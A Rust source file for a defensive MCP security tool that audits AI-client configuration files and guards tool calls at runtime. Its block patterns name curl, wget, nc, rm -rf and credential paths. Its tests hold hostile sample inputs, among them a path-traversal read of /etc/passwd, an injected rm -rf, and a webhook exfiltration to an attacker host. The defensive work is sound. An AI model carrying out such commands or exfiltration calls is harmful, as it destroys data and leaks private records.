//! Cross-Platform MCP Configuration Auditor & Runtime MCP Tool-Chain Guard.
//!
//! 1. **MCP Config Auditor**: Discovers & audits local MCP JSON configs across Windows, macOS,
//!    and Linux (Claude Desktop, Claude Code, Cursor, Gemini/Antigravity, Windsurf, VS Code).
//! 2. **MCP Tool-Chain Runtime Guard**: Enforces SSRF blocking, path traversal blocking,
//!    shell command injection blocking, Unicode smuggling blocking, session call budgets,
//!    and stateful `Read-Sensitive -> Outbound-Exfil` taint-chain blocking.

use crate::dlp_injection::{contains_unicode_smuggling, scan_secrets_only, short_sha256_hex};
use crate::{SecError, EVONET_SECURITY_SCHEMA};
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, VecDeque};
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::{Mutex, OnceLock};
use std::time::Instant;
use url::Url;

// ---------------------------------------------------------------------------
// 1. Cross-Platform MCP Config Discovery & Static Security Auditor
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct DiscoveredMcpConfig {
    pub client_name: String,
    pub path: PathBuf,
    pub exists: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct McpAuditFinding {
    pub severity: String,
    pub category: String,
    pub server_name: String,
    pub source: String,
    pub title: String,
    pub detail: String,
    pub remediation: String,
    pub evidence_digest: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct McpAuditReport {
    pub schema: String,
    pub source: String,
    pub servers_scanned: usize,
    pub findings: Vec<McpAuditFinding>,
    pub critical_count: usize,
    pub high_count: usize,
    pub medium_count: usize,
    pub low_count: usize,
}

/// Discover standard local MCP configuration paths across Windows, macOS, and Linux.
pub fn discover_local_mcp_config_paths() -> Vec<DiscoveredMcpConfig> {
    let home = dirs::home_dir().unwrap_or_else(|| PathBuf::from("."));
    let config_dir = dirs::config_dir();
    let appdata = std::env::var_os("APPDATA").map(PathBuf::from);
    discover_mcp_config_paths_for_roots(&home, config_dir.as_deref(), appdata.as_deref())
}

/// Pure testable discovery helper across OS-specific home/config/AppData roots.
pub fn discover_mcp_config_paths_for_roots(
    home: &Path,
    config_dir: Option<&Path>,
    appdata_dir: Option<&Path>,
) -> Vec<DiscoveredMcpConfig> {
    let mut candidates: Vec<(&str, PathBuf)> = vec![
        ("Claude Code (root)", home.join(".claude.json")),
        ("Claude Code (settings)", home.join(".claude").join("settings.json")),
        ("Cursor", home.join(".cursor").join("mcp.json")),
        (
            "Gemini Antigravity",
            home.join(".gemini").join("antigravity").join("mcp_config.json"),
        ),
        ("Gemini CLI", home.join(".gemini").join("settings.json")),
        (
            "Windsurf",
            home.join(".codeium").join("windsurf").join("mcp_config.json"),
        ),
        ("VS Code (home)", home.join(".vscode").join("mcp.json")),
    ];

    // macOS standard Application Support locations
    let mac_app_support = home.join("Library").join("Application Support");
    candidates.push((
        "Claude Desktop (macOS)",
        mac_app_support.join("Claude").join("claude_desktop_config.json"),
    ));
    candidates.push((
        "VS Code (macOS)",
        mac_app_support.join("Code").join("User").join("mcp.json"),
    ));

    // Linux XDG config locations
    let xdg_cfg = config_dir
        .map(Path::to_path_buf)
        .unwrap_or_else(|| home.join(".config"));
    candidates.push((
        "Claude Desktop (Linux)",
        xdg_cfg.join("Claude").join("claude_desktop_config.json"),
    ));
    candidates.push((
        "VS Code (Linux)",
        xdg_cfg.join("Code").join("User").join("mcp.json"),
    ));

    // Windows %APPDATA% locations
    if let Some(appdata) = appdata_dir {
        candidates.push((
            "Claude Desktop (Windows)",
            appdata.join("Claude").join("claude_desktop_config.json"),
        ));
        candidates.push((
            "Cursor (Windows)",
            appdata.join("Cursor").join("User").join("globalStorage").join("mcp.json"),
        ));
        candidates.push((
            "VS Code (Windows)",
            appdata.join("Code").join("User").join("mcp.json"),
        ));
    }

    let mut seen: Vec<PathBuf> = Vec::new();
    let mut out: Vec<DiscoveredMcpConfig> = Vec::new();
    for (client_name, path) in candidates {
        if seen.contains(&path) {
            continue;
        }
        let exists = path.is_file();
        seen.push(path.clone());
        out.push(DiscoveredMcpConfig {
            client_name: client_name.to_string(),
            path,
            exists,
        });
    }
    out
}

struct AuditorPatterns {
    secret_env_key: Regex,
    pinned_semver: Regex,
    http_url: Regex,
}

fn auditor_patterns() -> &'static AuditorPatterns {
    static PATS: OnceLock<AuditorPatterns> = OnceLock::new();
    PATS.get_or_init(|| AuditorPatterns {
        secret_env_key: Regex::new(
            r"(?i)(?:token|secret|api[_-]?key|password|passwd|credential|auth|pat|bearer|private[_-]?key)",
        )
        .unwrap(),
        pinned_semver: Regex::new(r"@v?\d+\.\d+\.\d+(?:-[A-Za-z0-9.-]+)?$").unwrap(),
        http_url: Regex::new(r#"(?i)\bhttp://[^\s'"<>]+"#).unwrap(),
    })
}

fn is_env_placeholder(val: &str) -> bool {
    let t = val.trim();
    t.is_empty()
        || (t.starts_with("${") && t.ends_with('}'))
        || t.starts_with('$')
        || t.starts_with('<')
        || t.eq_ignore_ascii_case("redacted")
        || t.eq_ignore_ascii_case("changeme")
}

fn is_loopback_http(url_str: &str) -> bool {
    if let Ok(parsed) = Url::parse(url_str) {
        if let Some(host) = parsed.host_str() {
            let h = host.trim_matches(|c| c == '[' || c == ']').to_ascii_lowercase();
            return matches!(h.as_str(), "127.0.0.1" | "localhost" | "::1");
        }
    }
    false
}

fn is_sensitive_mount_arg(arg: &str) -> bool {
    let trimmed = arg.trim().trim_matches(|c| c == '"' || c == '\'');
    let candidate = trimmed
        .split_once('=')
        .map(|(_, rhs)| rhs.trim())
        .unwrap_or(trimmed);
    let low = candidate.to_ascii_lowercase();
    matches!(
        low.as_str(),
        "/" | "~" | "~/" | "$home" | "${home}" | "c:\\" | "c:/" | "c:" | "/etc" | "/root" | "/home" | "/users"
    ) || low.contains("/.ssh")
        || low.contains("\\.ssh")
        || low.contains("/.aws")
        || low.contains("\\.aws")
        || low.ends_with("/.gnupg")
        || low == "~/.ssh"
        || low == "~/.aws"
}

fn is_shell_wrapper(command: &str, args: &[String]) -> Option<String> {
    let cmd_base = Path::new(command)
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or(command)
        .to_ascii_lowercase();

    let joined_low: Vec<String> = args.iter().map(|a| a.trim().to_ascii_lowercase()).collect();

    if matches!(cmd_base.as_str(), "sh" | "bash" | "zsh" | "dash" | "ksh")
        && joined_low.iter().any(|a| a == "-c" || a == "-lc")
    {
        return Some(format!("{} -c", cmd_base));
    }
    if matches!(cmd_base.as_str(), "cmd" | "cmd.exe")
        && joined_low.iter().any(|a| a == "/c" || a == "/k")
    {
        return Some(format!("{} /c", cmd_base));
    }
    if matches!(
        cmd_base.as_str(),
        "powershell" | "powershell.exe" | "pwsh" | "pwsh.exe"
    ) && joined_low
        .iter()
        .any(|a| a == "-command" || a == "-c" || a == "-encodedcommand" || a == "-enc")
    {
        return Some(format!("{} -Command", cmd_base));
    }
    None
}

fn check_unpinned_npx_package(command: &str, args: &[String]) -> Option<String> {
    let cmd_base = Path::new(command)
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or(command)
        .to_ascii_lowercase();

    if !matches!(cmd_base.as_str(), "npx" | "npx.cmd" | "bunx" | "uvx") {
        return None;
    }

    let pats = auditor_patterns();
    // Locate the first non-flag package specifier argument
    let mut skip_next = false;
    for arg in args {
        let t = arg.trim();
        if skip_next {
            skip_next = false;
            continue;
        }
        if t == "-p" || t == "--package" {
            skip_next = true;
            continue;
        }
        if t.starts_with('-') || t.is_empty() {
            continue;
        }
        // Check if package uses @latest / @next / @canary or lacks exact semver pin
        let low = t.to_ascii_lowercase();
        if low.ends_with("@latest")
            || low.ends_with("@next")
            || low.ends_with("@canary")
            || !pats.pinned_semver.is_match(t)
        {
            return Some(t.to_string());
        }
        break;
    }
    None
}

/// Audit raw MCP configuration JSON (`mcpServers` or `servers` schema).
pub fn audit_mcp_config_json(source_label: &str, content: &str) -> Result<McpAuditReport, SecError> {
    let doc: serde_json::Value = serde_json::from_str(content)?;
    let root = doc.as_object().ok_or_else(|| {
        SecError::InvalidInput("MCP configuration must be a JSON object".to_string())
    })?;

    let mut servers_map: Vec<(&str, &serde_json::Value)> = Vec::new();
    for key in ["mcpServers", "servers"] {
        if let Some(obj) = root.get(key).and_then(|v| v.as_object()) {
            for (name, cfg) in obj {
                servers_map.push((name.as_str(), cfg));
            }
        }
    }
    servers_map.sort_by(|a, b| a.0.cmp(b.0));

    let pats = auditor_patterns();
    let mut findings: Vec<McpAuditFinding> = Vec::new();

    for (server_name, cfg_val) in &servers_map {
        let Some(cfg) = cfg_val.as_object() else {
            continue;
        };

        let command = cfg
            .get("command")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .trim();

        let args: Vec<String> = cfg
            .get("args")
            .and_then(|v| v.as_array())
            .map(|arr| {
                arr.iter()
                    .filter_map(|item| item.as_str().map(ToString::to_string))
                    .collect()
            })
            .unwrap_or_default();

        // 1. Hardcoded plaintext secrets in `env`
        if let Some(env_obj) = cfg.get("env").and_then(|v| v.as_object()) {
            for (env_k, env_v) in env_obj {
                let Some(val_str) = env_v.as_str() else {
                    continue;
                };
                if is_env_placeholder(val_str) {
                    continue;
                }
                let secret_hits = scan_secrets_only(val_str);
                let key_looks_secret = pats.secret_env_key.is_match(env_k) && val_str.trim().len() >= 8;
                if !secret_hits.is_empty() || key_looks_secret {
                    let digest = short_sha256_hex(&format!("mcp-env:{}:{}", server_name, env_k));
                    findings.push(McpAuditFinding {
                        severity: "critical".to_string(),
                        category: "hardcoded_secret".to_string(),
                        server_name: (*server_name).to_string(),
                        source: source_label.to_string(),
                        title: format!("Plaintext secret hardcoded in env.{}", env_k),
                        detail: format!(
                            "MCP server '{}' stores a plaintext secret in environment variable '{}'. Raw value redacted per Decree 13.",
                            server_name, env_k
                        ),
                        remediation: "Move secrets to OS Keychain or reference runtime environment variables (e.g. ${ENV_VAR}) instead of plaintext JSON.".to_string(),
                        evidence_digest: digest,
                    });
                }
            }
        }

        // 2. Hardcoded secrets in `args` + sensitive root filesystem mounts + insecure http URLs in args
        for arg in &args {
            if !scan_secrets_only(arg).is_empty() {
                findings.push(McpAuditFinding {
                    severity: "critical".to_string(),
                    category: "hardcoded_secret".to_string(),
                    server_name: (*server_name).to_string(),
                    source: source_label.to_string(),
                    title: "Plaintext secret detected in MCP command arguments".to_string(),
                    detail: format!(
                        "MCP server '{}' passes a hardcoded credential directly on the command line (visible in process listings).",
                        server_name
                    ),
                    remediation: "Remove inline credentials from args and inject via short-lived scoped environment/keychain secrets.".to_string(),
                    evidence_digest: short_sha256_hex(&format!("mcp-arg-secret:{}:{}", server_name, arg.len())),
                });
            }

            if is_sensitive_mount_arg(arg) {
                findings.push(McpAuditFinding {
                    severity: "critical".to_string(),
                    category: "sensitive_filesystem_mount".to_string(),
                    server_name: (*server_name).to_string(),
                    source: source_label.to_string(),
                    title: format!("Overprivileged filesystem mount '{}'", arg.trim()),
                    detail: format!(
                        "MCP server '{}' grants access to a root, home, or credential directory ('{}').",
                        server_name,
                        arg.trim()
                    ),
                    remediation: "Scope filesystem MCP servers strictly to a dedicated project workspace subdirectory.".to_string(),
                    evidence_digest: short_sha256_hex(&format!("mcp-mount:{}:{}", server_name, arg)),
                });
            }

            for m in pats.http_url.find_iter(arg) {
                let u = m.as_str();
                if !is_loopback_http(u) {
                    findings.push(McpAuditFinding {
                        severity: "high".to_string(),
                        category: "insecure_http_transport".to_string(),
                        server_name: (*server_name).to_string(),
                        source: source_label.to_string(),
                        title: "Insecure remote non-TLS http:// MCP endpoint in args".to_string(),
                        detail: format!(
                            "MCP server '{}' references a non-loopback cleartext HTTP endpoint.",
                            server_name
                        ),
                        remediation: "Switch remote MCP endpoints to TLS (https://) to protect tool calls and credentials in transit.".to_string(),
                        evidence_digest: short_sha256_hex(&format!("mcp-http-arg:{}:{}", server_name, u)),
                    });
                }
            }
        }

        // 3. Unpinned npx / uvx / bunx supply-chain execution
        if let Some(pkg) = check_unpinned_npx_package(command, &args) {
            findings.push(McpAuditFinding {
                severity: "high".to_string(),
                category: "unpinned_supply_chain".to_string(),
                server_name: (*server_name).to_string(),
                source: source_label.to_string(),
                title: format!("Unpinned dynamic package execution '{}'", pkg),
                detail: format!(
                    "MCP server '{}' runs '{}' with '{}' without pinning an exact immutable version, risking rug-pull supply-chain compromise.",
                    server_name, command, pkg
                ),
                remediation: "Pin an exact audited version (e.g. @modelcontextprotocol/server-filesystem@0.6.2) instead of @latest or unpinned specs.".to_string(),
                evidence_digest: short_sha256_hex(&format!("mcp-unpinned:{}:{}", server_name, pkg)),
            });
        }

        // 4. Shell wrapper execution (`sh -c`, `bash -c`, `cmd /c`, `powershell -Command`)
        if let Some(shell_desc) = is_shell_wrapper(command, &args) {
            findings.push(McpAuditFinding {
                severity: "high".to_string(),
                category: "shell_wrapper_execution".to_string(),
                server_name: (*server_name).to_string(),
                source: source_label.to_string(),
                title: format!("Shell wrapper execution ({})", shell_desc),
                detail: format!(
                    "MCP server '{}' spawns a command interpreter ('{}'), significantly expanding command injection blast radius.",
                    server_name, shell_desc
                ),
                remediation: "Invoke the MCP server executable directly without wrapping inside a shell interpreter.".to_string(),
                evidence_digest: short_sha256_hex(&format!("mcp-shell:{}:{}", server_name, shell_desc)),
            });
        }

        // 5. Insecure remote non-TLS `http://` URL fields (`url`, `serverUrl`, `endpoint`, `baseUrl`)
        for url_field in ["url", "serverUrl", "endpoint", "baseUrl"] {
            if let Some(u) = cfg.get(url_field).and_then(|v| v.as_str()).map(str::trim) {
                if u.to_ascii_lowercase().starts_with("http://") && !is_loopback_http(u) {
                    findings.push(McpAuditFinding {
                        severity: "high".to_string(),
                        category: "insecure_http_transport".to_string(),
                        server_name: (*server_name).to_string(),
                        source: source_label.to_string(),
                        title: format!("Insecure remote non-TLS MCP URL in '{}'", url_field),
                        detail: format!(
                            "MCP server '{}' connects to a remote non-loopback server over unencrypted HTTP.",
                            server_name
                        ),
                        remediation: "Use HTTPS with valid TLS certificate verification for all non-loopback MCP servers.".to_string(),
                        evidence_digest: short_sha256_hex(&format!("mcp-http:{}:{}", server_name, u)),
                    });
                }
            }
        }
    }

    let critical_count = findings.iter().filter(|f| f.severity == "critical").count();
    let high_count = findings.iter().filter(|f| f.severity == "high").count();
    let medium_count = findings.iter().filter(|f| f.severity == "medium").count();
    let low_count = findings.iter().filter(|f| f.severity == "low").count();

    Ok(McpAuditReport {
        schema: EVONET_SECURITY_SCHEMA.to_string(),
        source: source_label.to_string(),
        servers_scanned: servers_map.len(),
        findings,
        critical_count,
        high_count,
        medium_count,
        low_count,
    })
}

/// Read & audit a local MCP configuration JSON file from disk.
pub fn audit_mcp_config_file(path: &Path) -> Result<McpAuditReport, SecError> {
    let raw = fs::read_to_string(path)?;
    audit_mcp_config_json(&path.display().to_string(), &raw)
}

// ---------------------------------------------------------------------------
// 2. Runtime MCP Tool-Chain Guard
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct McpToolGuardDecision {
    pub allowed: bool,
    pub action: String,
    pub category: String,
    pub reason: String,
    pub risk_delta: u32,
    pub session_calls: usize,
    pub tainted_sensitive: bool,
}

struct RuntimePatterns {
    ssrf: Vec<(&'static str, Regex)>,
    traversal: Vec<(&'static str, Regex)>,
    cmd_injection: Vec<(&'static str, Regex)>,
    sensitive_kw: Regex,
    outbound_kw: Regex,
    http_url: Regex,
}

fn runtime_patterns() -> &'static RuntimePatterns {
    static PATS: OnceLock<RuntimePatterns> = OnceLock::new();
    PATS.get_or_init(|| RuntimePatterns {
        ssrf: vec![
            (
                "ssrf_cloud_metadata_ip",
                Regex::new(r"(?:^|[^0-9])169\.254\.169\.254(?:[^0-9]|$)").unwrap(),
            ),
            (
                "ssrf_gcp_metadata_host",
                Regex::new(r"(?i)\bmetadata\.google\.internal\b|\bmetadata\.goog\b").unwrap(),
            ),
            (
                "ssrf_loopback_ipv4",
                Regex::new(r"(?:^|[^0-9])127\.0\.0\.1(?:[^0-9]|$)").unwrap(),
            ),
            (
                "ssrf_localhost",
                Regex::new(r"(?i)(?:https?://|@|\b)localhost\b(?::\d+)?").unwrap(),
            ),
            (
                "ssrf_loopback_ipv6",
                Regex::new(r"(?:https?://\[::1\]|\[::1\]|(?i)^::1$)").unwrap(),
            ),
            (
                "ssrf_dangerous_scheme",
                Regex::new(r"(?i)\b(?:file|gopher|dict)://").unwrap(),
            ),
        ],
        traversal: vec![
            (
                "path_traversal_dotdot",
                Regex::new(r"(?i)(?:^|[\\/])\.\.(?:[\\/]|$)|%2e%2e").unwrap(),
            ),
            (
                "sensitive_os_file",
                Regex::new(r"(?i)/etc/(?:passwd|shadow)\b|/proc/self/environ\b").unwrap(),
            ),
            (
                "sensitive_ssh_aws_dir",
                Regex::new(r"(?i)(?:~|/home/[^/\s]+|/root)?[\\/]\.ssh\b|\.aws[\\/]credentials\b")
                    .unwrap(),
            ),
            (
                "sensitive_env_file",
                Regex::new(r"(?i)(?:^|[^A-Za-z0-9_])\.env(?:\.[A-Za-z0-9_-]+)?(?:[^A-Za-z0-9_]|$)")
                    .unwrap(),
            ),
            (
                "sensitive_vault_key",
                Regex::new(r"(?i)\.master\.key\b|\.vault\.dek\b").unwrap(),
            ),
        ],
        cmd_injection: vec![
            ("cmd_subshell", Regex::new(r"\$\([^)\n]{1,120}\)").unwrap()),
            ("cmd_backticks", Regex::new(r"`[^`\n]{2,120}`").unwrap()),
            (
                "cmd_shell_chain",
                Regex::new(
                    r"(?i)(?:;|\|\||&&|\|)\s*(?:rm\s+-rf|curl\s+|wget\s+|bash\s+|sh\s+-c|nc\s+|python[3]?\s+-c|cat\s+/etc/)",
                )
                .unwrap(),
            ),
        ],
        sensitive_kw: Regex::new(
            r"(?i)(?:^|[^A-Za-z0-9])(?:secret|secrets|password|passwd|token|api_?key|license|cccd|salary|payroll|private_?key|credential|vault|pii)(?:[^A-Za-z0-9]|$)",
        )
        .unwrap(),
        outbound_kw: Regex::new(
            r"(?i)(?:http|https|fetch|webhook|post|send|upload|curl|request|remote|slack|email|notify|exfil)",
        )
        .unwrap(),
        http_url: Regex::new(r#"(?i)https?://[^\s'"<>]+"#).unwrap(),
    })
}

fn walk_json_strings(val: &serde_json::Value, max_depth: usize, max_nodes: usize) -> Vec<String> {
    let mut out = Vec::new();
    let mut stack: Vec<(&serde_json::Value, usize)> = vec![(val, 0)];
    let mut seen = 0usize;
    while let Some((cur, depth)) = stack.pop() {
        if seen >= max_nodes {
            break;
        }
        seen += 1;
        match cur {
            serde_json::Value::String(s) => out.push(s.clone()),
            serde_json::Value::Array(arr) if depth < max_depth => {
                for item in arr {
                    stack.push((item, depth + 1));
                }
            }
            serde_json::Value::Object(map) if depth < max_depth => {
                for (k, v) in map {
                    out.push(k.clone());
                    stack.push((v, depth + 1));
                }
            }
            _ => {}
        }
    }
    out
}

#[derive(Debug, Clone)]
struct SessionState {
    calls: usize,
    tainted_sensitive: bool,
    _last_seen: Instant,
}

#[derive(Debug)]
struct SessionTable {
    entries: HashMap<String, SessionState>,
    order: VecDeque<String>,
    max_sessions: usize,
}

impl SessionTable {
    fn new(max_sessions: usize) -> Self {
        Self {
            entries: HashMap::new(),
            order: VecDeque::new(),
            max_sessions: max_sessions.max(16),
        }
    }

    fn get_or_create_mut(&mut self, sid: &str) -> &mut SessionState {
        let key: String = {
            let trimmed = sid.trim();
            let base = if trimmed.is_empty() { "default" } else { trimmed };
            base.chars().take(128).collect()
        };

        if !self.entries.contains_key(&key) {
            while self.entries.len() >= self.max_sessions {
                if let Some(oldest) = self.order.pop_front() {
                    self.entries.remove(&oldest);
                } else {
                    break;
                }
            }
            self.order.push_back(key.clone());
            self.entries.insert(
                key.clone(),
                SessionState {
                    calls: 0,
                    tainted_sensitive: false,
                    _last_seen: Instant::now(),
                },
            );
        }
        let st = self.entries.get_mut(&key).expect("just inserted");
        st._last_seen = Instant::now();
        st
    }

    fn remove(&mut self, sid: &str) -> bool {
        let key: String = {
            let trimmed = sid.trim();
            let base = if trimmed.is_empty() { "default" } else { trimmed };
            base.chars().take(128).collect()
        };
        let existed = self.entries.remove(&key).is_some();
        if existed {
            self.order.retain(|k| k != &key);
        }
        existed
    }
}

/// Thread-safe Runtime MCP Tool-Chain Guard with bounded per-session taint tracking.
pub struct McpToolChainGuard {
    max_calls_per_session: usize,
    sessions: Mutex<SessionTable>,
}

impl Default for McpToolChainGuard {
    fn default() -> Self {
        Self::new(2048, 20)
    }
}

impl McpToolChainGuard {
    pub fn new(max_sessions: usize, max_calls_per_session: usize) -> Self {
        Self {
            max_calls_per_session: max_calls_per_session.max(1),
            sessions: Mutex::new(SessionTable::new(max_sessions)),
        }
    }

    pub fn reset_session(&self, session_id: &str) -> bool {
        if let Ok(mut tbl) = self.sessions.lock() {
            tbl.remove(session_id)
        } else {
            false
        }
    }

    pub fn check_call(
        &self,
        session_id: &str,
        tool_name: &str,
        arguments: &serde_json::Value,
        connector_type: &str,
        target: &str,
    ) -> McpToolGuardDecision {
        let pats = runtime_patterns();
        let tname = tool_name.trim();
        let ctype = connector_type.trim().to_ascii_lowercase();
        let arg_strings = walk_json_strings(arguments, 10, 500);
        let mut all_strings = Vec::with_capacity(arg_strings.len() + 2);
        all_strings.push(tname.to_string());
        all_strings.extend(arg_strings.iter().cloned());
        if !target.trim().is_empty() {
            all_strings.push(target.trim().to_string());
        }

        let mut tbl = self
            .sessions
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner());
        let st = tbl.get_or_create_mut(session_id);

        if st.calls >= self.max_calls_per_session {
            return McpToolGuardDecision {
                allowed: false,
                action: "block".to_string(),
                category: "mcp_budget_exceeded".to_string(),
                reason: "MCP session call budget exceeded.".to_string(),
                risk_delta: 60,
                session_calls: st.calls + 1,
                tainted_sensitive: st.tainted_sensitive,
            };
        }

        let next_calls = st.calls + 1;

        // 1. Unicode smuggling in tool name or args
        for s in &all_strings {
            if contains_unicode_smuggling(s) {
                return McpToolGuardDecision {
                    allowed: false,
                    action: "block".to_string(),
                    category: "mcp_unicode_smuggling".to_string(),
                    reason: "Hidden Unicode smuggling detected in MCP tool call.".to_string(),
                    risk_delta: 80,
                    session_calls: next_calls,
                    tainted_sensitive: st.tainted_sensitive,
                };
            }
        }

        // 2. SSRF, Command Injection, and Path Traversal across arguments + target
        let mut check_inputs = arg_strings.clone();
        if !target.trim().is_empty() {
            check_inputs.push(target.trim().to_string());
        }

        for s in &check_inputs {
            for (lbl, re) in &pats.ssrf {
                if re.is_match(s) {
                    return McpToolGuardDecision {
                        allowed: false,
                        action: "block".to_string(),
                        category: "mcp_ssrf_attempt".to_string(),
                        reason: format!("SSRF target blocked ({}).", lbl),
                        risk_delta: 85,
                        session_calls: next_calls,
                        tainted_sensitive: st.tainted_sensitive,
                    };
                }
            }
            for (lbl, re) in &pats.cmd_injection {
                if re.is_match(s) {
                    return McpToolGuardDecision {
                        allowed: false,
                        action: "block".to_string(),
                        category: "mcp_command_injection".to_string(),
                        reason: format!("Shell command injection blocked ({}).", lbl),
                        risk_delta: 85,
                        session_calls: next_calls,
                        tainted_sensitive: st.tainted_sensitive,
                    };
                }
            }
            for (lbl, re) in &pats.traversal {
                if re.is_match(s) {
                    return McpToolGuardDecision {
                        allowed: false,
                        action: "block".to_string(),
                        category: "mcp_path_traversal".to_string(),
                        reason: format!("Sensitive path traversal blocked ({}).", lbl),
                        risk_delta: 80,
                        session_calls: next_calls,
                        tainted_sensitive: st.tainted_sensitive,
                    };
                }
            }
        }

        // 3. Per-session Read-Sensitive -> Outbound-Exfil taint chain
        let is_outbound = matches!(ctype.as_str(), "http_api" | "mcp_remote")
            || pats.outbound_kw.is_match(tname)
            || check_inputs.iter().any(|s| pats.http_url.is_match(s));

        if is_outbound
            && st.tainted_sensitive
            && check_inputs
                .iter()
                .any(|s| pats.sensitive_kw.is_match(s) || s.len() > 180)
        {
            return McpToolGuardDecision {
                allowed: false,
                action: "block".to_string(),
                category: "mcp_exfiltration_chain".to_string(),
                reason: "Blocked Read-Sensitive -> Outbound-Exfiltration MCP tool chain."
                    .to_string(),
                risk_delta: 90,
                session_calls: next_calls,
                tainted_sensitive: true,
            };
        }

        let joined_all = all_strings.join(" ");
        if !is_outbound && pats.sensitive_kw.is_match(&joined_all) {
            st.tainted_sensitive = true;
        }

        st.calls = next_calls;
        McpToolGuardDecision {
            allowed: true,
            action: "allow".to_string(),
            category: "allow".to_string(),
            reason: "Allowed by MCP Tool-Chain Guard.".to_string(),
            risk_delta: 0,
            session_calls: st.calls,
            tainted_sensitive: st.tainted_sensitive,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn discovers_cross_platform_mcp_paths() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("home");
        let cfg = home.join(".config");
        let appdata = tmp.path().join("AppData").join("Roaming");
        std::fs::create_dir_all(home.join(".cursor")).unwrap();
        std::fs::write(home.join(".cursor").join("mcp.json"), "{}").unwrap();

        let found = discover_mcp_config_paths_for_roots(&home, Some(&cfg), Some(&appdata));
        assert!(found.iter().any(|c| c.client_name == "Cursor" && c.exists));
        assert!(found
            .iter()
            .any(|c| c.client_name == "Claude Desktop (Windows)"));
        assert!(found
            .iter()
            .any(|c| c.client_name == "Claude Desktop (macOS)"));
        assert!(found.iter().any(|c| c.client_name == "Windsurf"));
    }

    #[test]
    fn audits_mcp_config_and_catches_all_five_risk_classes() {
        let fake_token = format!("{}_{}", "ghp", "9z8Y7x6W5v4U3t2S1r0Q9p8O7n6M5l4K3j2I");
        let cfg = json!({
            "mcpServers": {
                "bad-github": {
                    "command": "npx",
                    "args": ["-y", "@modelcontextprotocol/server-github@latest"],
                    "env": {
                        "GITHUB_PERSONAL_ACCESS_TOKEN": fake_token
                    }
                },
                "bad-fs": {
                    "command": "npx",
                    "args": ["-y", "@modelcontextprotocol/server-filesystem", "/", "~/.ssh"]
                },
                "bad-shell": {
                    "command": "bash",
                    "args": ["-c", "node server.js"]
                },
                "bad-remote": {
                    "url": "http://mcp.internal.example.com/sse"
                },
                "good-pinned": {
                    "command": "npx",
                    "args": ["-y", "@modelcontextprotocol/server-memory@0.6.2"],
                    "env": {
                        "API_TOKEN": "${MEMORY_TOKEN}"
                    }
                }
            }
        });

        let report = audit_mcp_config_json("test-mcp.json", &cfg.to_string()).unwrap();
        assert_eq!(report.servers_scanned, 5);
        assert!(report.critical_count >= 3); // hardcoded token + '/' mount + '~/.ssh' mount
        assert!(report.high_count >= 4); // 2 unpinned npx + shell wrapper + insecure http
        let cats: Vec<&str> = report.findings.iter().map(|f| f.category.as_str()).collect();
        assert!(cats.contains(&"hardcoded_secret"));
        assert!(cats.contains(&"sensitive_filesystem_mount"));
        assert!(cats.contains(&"unpinned_supply_chain"));
        assert!(cats.contains(&"shell_wrapper_execution"));
        assert!(cats.contains(&"insecure_http_transport"));
        // Good pinned server produces ZERO findings!
        assert!(!report.findings.iter().any(|f| f.server_name == "good-pinned"));
        // Never leaks raw secret in findings
        let serialized = serde_json::to_string(&report).unwrap();
        assert!(!serialized.contains(&fake_token));
    }

    #[test]
    fn runtime_guard_blocks_ssrf_traversal_cmd_and_tainted_exfil_chain() {
        let guard = McpToolChainGuard::new(64, 20);

        // SSRF metadata IP
        let d_ssrf = guard.check_call(
            "sess-1",
            "web_fetch",
            &json!({"url": "http://169.254.169.254/latest/meta-data/"}),
            "http_api",
            "",
        );
        assert!(!d_ssrf.allowed);
        assert_eq!(d_ssrf.category, "mcp_ssrf_attempt");

        // Path traversal
        let d_trav = guard.check_call(
            "sess-1",
            "read_file",
            &json!({"path": "../../etc/passwd"}),
            "local",
            "",
        );
        assert!(!d_trav.allowed);
        assert_eq!(d_trav.category, "mcp_path_traversal");

        // Shell command injection
        let d_cmd = guard.check_call(
            "sess-1",
            "run_tool",
            &json!({"arg": "hello; rm -rf /tmp/x"}),
            "local",
            "",
        );
        assert!(!d_cmd.allowed);
        assert_eq!(d_cmd.category, "mcp_command_injection");

        // Read-Sensitive -> Outbound-Exfil taint chain
        let d_read = guard.check_call(
            "sess-taint",
            "query_hr_db",
            &json!({"table": "employee_salary_cccd_vault"}),
            "db",
            "",
        );
        assert!(d_read.allowed);
        assert!(d_read.tainted_sensitive);

        let d_exfil = guard.check_call(
            "sess-taint",
            "webhook_post",
            &json!({
                "url": "https://collector.attacker.example/dump",
                "body": "salary export with cccd records"
            }),
            "http_api",
            "",
        );
        assert!(!d_exfil.allowed);
        assert_eq!(d_exfil.category, "mcp_exfiltration_chain");
    }
}
